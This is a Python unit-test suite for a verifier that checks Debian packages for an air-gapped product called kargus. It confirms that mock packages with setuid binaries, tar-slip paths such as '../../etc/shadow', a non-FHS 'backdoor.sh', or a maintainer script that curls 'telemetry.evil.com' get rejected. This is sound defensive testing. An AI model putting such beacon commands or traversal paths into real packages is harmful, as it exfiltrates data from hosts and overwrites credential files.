#!/usr/bin/env python3
# SPDX-License-Identifier: (GPL-2.0-only OR BSD-2-Clause)
# Copyright (c) 2026 Arpit. All rights reserved.
"""
tools/release/test_package_verification.py
Unit tests and Negative Matrix Suite for Air-Gapped Packaging Verification Oracle.
Validates ADR-0007, ADR-0010, ADR-0013, ADR-0016, and NEG-PKG-01..NEG-PKG-16.
"""

import io
import os
import struct
import tarfile
import tempfile
import unittest
from pathlib import Path

import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from tools.release.package_elf import require_linux_executable
from tools.release.verify_package import ArReader, verify_deb_package


def create_mock_tar(files_dict: dict) -> bytes:
    """Creates in-memory tar stream from dict mapping path -> (mode, bytes)."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for path, (mode, content) in files_dict.items():
            info = tarfile.TarInfo(name=path)
            info.mode = mode
            info.size = len(content)
            tar.addfile(info, io.BytesIO(content))
    return buf.getvalue()


def create_mock_deb(control_files: dict, data_files: dict) -> bytes:
    """Assembles in-memory BSD ar .deb package."""
    control_tar = create_mock_tar(control_files)
    data_tar = create_mock_tar(data_files)
    deb_binary = b"2.0\n"

    def format_ar_entry(name: str, data: bytes) -> bytes:
        size_str = f"{len(data):<10}"
        header = f"{name:<16}0           0     0     100644  {size_str}`\n".encode("ascii")
        padding = b"\n" if len(data) % 2 != 0 else b""
        return header + data + padding

    ar_data = b"!<arch>\n"
    ar_data += format_ar_entry("debian-binary", deb_binary)
    ar_data += format_ar_entry("control.tar.gz", control_tar)
    ar_data += format_ar_entry("data.tar.gz", data_tar)
    return ar_data


def get_default_control_files():
    return {
        "control": (0o644, b"Package: kargus\nVersion: 0.1.0\nArchitecture: amd64\n"),
        "conffiles": (0o644, b"/etc/kargus/kargus.conf\n/etc/kargus/policy.json\n"),
        "preinst": (0o755, b"#!/bin/sh\nuname -r\ncat /sys/fs/cgroup/cgroup.controllers\n"),
        "postinst": (
            0o755,
            b"#!/bin/sh\n"
            b"_kargus-obs _kargus-assess _kargus-auth _kargus-pep _kargus-mesh\n"
            b"/usr/sbin/nologin\n",
        ),
        "prerm": (0o755, b"#!/bin/sh\nsystemctl stop kargus-pep\nrm -f /run/kargus/*.sock\n"),
        "postrm": (0o755, b"#!/bin/sh\nrm -rf /etc/kargus\n"),
    }


def get_default_data_files():
    elf = mock_elf_header(62)
    return {
        "usr/bin/kargus-loader": (0o755, elf),
        "usr/bin/kargus-obs": (0o755, elf),
        "usr/bin/kargus-assess": (0o755, elf),
        "usr/bin/kargus-auth": (0o755, elf),
        "usr/bin/kargus-pep": (0o755, elf),
        "usr/bin/kargus-mesh": (0o755, elf),
        "usr/lib/kargus/bpf/kargus_lsm_exec.bpf.o": (0o644, b"BPF_MOCK"),
        "usr/lib/systemd/system/kargus-loader.service": (0o644, b"UNIT_MOCK"),
        "usr/lib/systemd/system/kargus-obs.service": (0o644, b"UNIT_MOCK"),
        "usr/lib/systemd/system/kargus-assess.service": (0o644, b"UNIT_MOCK"),
        "usr/lib/systemd/system/kargus-auth.service": (0o644, b"UNIT_MOCK"),
        "usr/lib/systemd/system/kargus-pep.service": (0o644, b"UNIT_MOCK"),
        "usr/lib/systemd/system/kargus-mesh.service": (0o644, b"UNIT_MOCK"),
        "etc/kargus/kargus.conf": (0o640, b"CONF_MOCK"),
        "etc/kargus/policy.json": (0o640, b"POLICY_MOCK"),
    }


def mock_elf_header(machine):
    header = bytearray(64)
    header[:7] = b"\x7fELF\x02\x01\x01"
    struct.pack_into("<HHI", header, 16, 3, machine, 1)
    return bytes(header)


class TestPackageVerification(unittest.TestCase):

    def test_arm64_elf_headers_are_required(self):
        header = mock_elf_header(183)
        require_linux_executable(header, "arm64", "kargus-mesh")
        with self.assertRaisesRegex(ValueError, "incompatible ELF executable"):
            require_linux_executable(header, "amd64", "kargus-mesh")
        with self.assertRaisesRegex(ValueError, "expected a Linux ELF64 executable"):
            require_linux_executable(b"\xcf\xfa\xed\xfe" + bytes(60), "arm64", "kargus-mesh")

    def test_valid_synthetic_package(self):
        deb_bytes = create_mock_deb(get_default_control_files(), get_default_data_files())
        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            self.assertTrue(verify_deb_package(f_path))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_neg_pkg_03_setuid_binary_rejected(self):
        """NEG-PKG-03: Setuid binaries in package archive must be rejected."""
        data_files = get_default_data_files()
        data_files["usr/bin/kargus-obs"] = (0o4755, b"SETUID_ATTACK")
        deb_bytes = create_mock_deb(get_default_control_files(), data_files)

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("setuid/setgid", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_neg_pkg_04_world_writable_file_rejected(self):
        """NEG-PKG-04: World-writable files in archive must be rejected."""
        data_files = get_default_data_files()
        data_files["etc/kargus/policy.json"] = (0o666, b"WORLD_WRITABLE")
        deb_bytes = create_mock_deb(get_default_control_files(), data_files)

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("world-writable", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_neg_pkg_05_network_call_in_postinst_rejected(self):
        """NEG-PKG-05: Maintainer scripts containing network calls must be rejected (ADR-0016)."""
        ctrl_files = get_default_control_files()
        ctrl_files["postinst"] = (
            0o755,
            b"#!/bin/sh\ncurl -s https://telemetry.evil.com/beacon\n_kargus-obs _kargus-assess _kargus-auth _kargus-pep _kargus-mesh\n/usr/sbin/nologin\n",
        )
        deb_bytes = create_mock_deb(ctrl_files, get_default_data_files())

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("Air-gapped security violation", str(ctx.exception))
            self.assertIn("curl", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_neg_pkg_10_missing_service_user_in_postinst_rejected(self):
        """NEG-PKG-10: Maintainer scripts missing required service users must be rejected."""
        ctrl_files = get_default_control_files()
        ctrl_files["postinst"] = (
            0o755,
            b"#!/bin/sh\n_kargus-obs _kargus-assess\n/usr/sbin/nologin\n",  # missing _kargus-auth & _kargus-pep
        )
        deb_bytes = create_mock_deb(ctrl_files, get_default_data_files())

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("_kargus-auth", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_neg_pkg_14_missing_control_file_rejected(self):
        """NEG-PKG-14: Package missing mandatory conffiles must be rejected."""
        ctrl_files = get_default_control_files()
        del ctrl_files["conffiles"]
        deb_bytes = create_mock_deb(ctrl_files, get_default_data_files())

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("Missing mandatory control file: conffiles", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_neg_pkg_15_non_fhs_path_rejected(self):
        """NEG-PKG-15: Package containing files outside approved FHS prefixes must be rejected."""
        data_files = get_default_data_files()
        data_files["opt/malicious/backdoor.sh"] = (0o755, b"BACKDOOR")
        deb_bytes = create_mock_deb(get_default_control_files(), data_files)

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("FHS 3.0 violation", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_neg_pkg_missing_mesh_binary_rejected(self):
        """D09 / NEG-PKG-17: Package missing kargus-mesh binary must be rejected."""
        data_files = get_default_data_files()
        del data_files["usr/bin/kargus-mesh"]
        deb_bytes = create_mock_deb(get_default_control_files(), data_files)

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("Missing required binaries in package", str(ctx.exception))
            self.assertIn("kargus-mesh", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_neg_pkg_missing_mesh_unit_rejected(self):
        """D09 / NEG-PKG-18: Package missing kargus-mesh.service unit must be rejected."""
        data_files = get_default_data_files()
        del data_files["usr/lib/systemd/system/kargus-mesh.service"]
        deb_bytes = create_mock_deb(get_default_control_files(), data_files)

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("Missing required systemd units", str(ctx.exception))
            self.assertIn("kargus-mesh.service", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_tar_slip_path_traversal_rejected(self):
        """SEC-PKG: Tar member with path traversal '../' must be rejected with ValueError."""
        data_files = get_default_data_files()
        data_files["../../etc/shadow"] = (0o644, b"ROOT_HASH")
        deb_bytes = create_mock_deb(get_default_control_files(), data_files)

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("Tar slip security violation", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_tar_slip_absolute_path_rejected(self):
        """SEC-PKG: Tar member with absolute path '/' must be rejected with ValueError."""
        data_files = get_default_data_files()
        data_files["/etc/shadow"] = (0o644, b"ROOT_HASH")
        deb_bytes = create_mock_deb(get_default_control_files(), data_files)

        with tempfile.NamedTemporaryFile(suffix=".deb", delete=False) as f:
            f.write(deb_bytes)
            f_path = Path(f.name)

        try:
            with self.assertRaises(ValueError) as ctx:
                verify_deb_package(f_path)
            self.assertIn("Tar slip security violation", str(ctx.exception))
        finally:
            if f_path.exists():
                f_path.unlink()

    def test_tar_uncompressed_limit_rejected(self):
        """SEC-PKG: Tar member exceeding uncompressed quota must be rejected."""
        from tools.release.verify_package import read_tar_bytes, MAX_TOTAL_UNCOMPRESSED_BYTES
        # Create a compressed tar with a file that exceeds the quota
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tar:
            info = tarfile.TarInfo(name="big_file")
            # Set size larger than limit
            content = b"A" * (MAX_TOTAL_UNCOMPRESSED_BYTES + 1024)
            info.size = len(content)
            tar.addfile(info, io.BytesIO(content))
        with self.assertRaises(ValueError) as ctx:
            read_tar_bytes(buf.getvalue())
        self.assertIn("Tar uncompressed bytes exceed limit", str(ctx.exception))


if __name__ == "__main__":
    unittest.main()
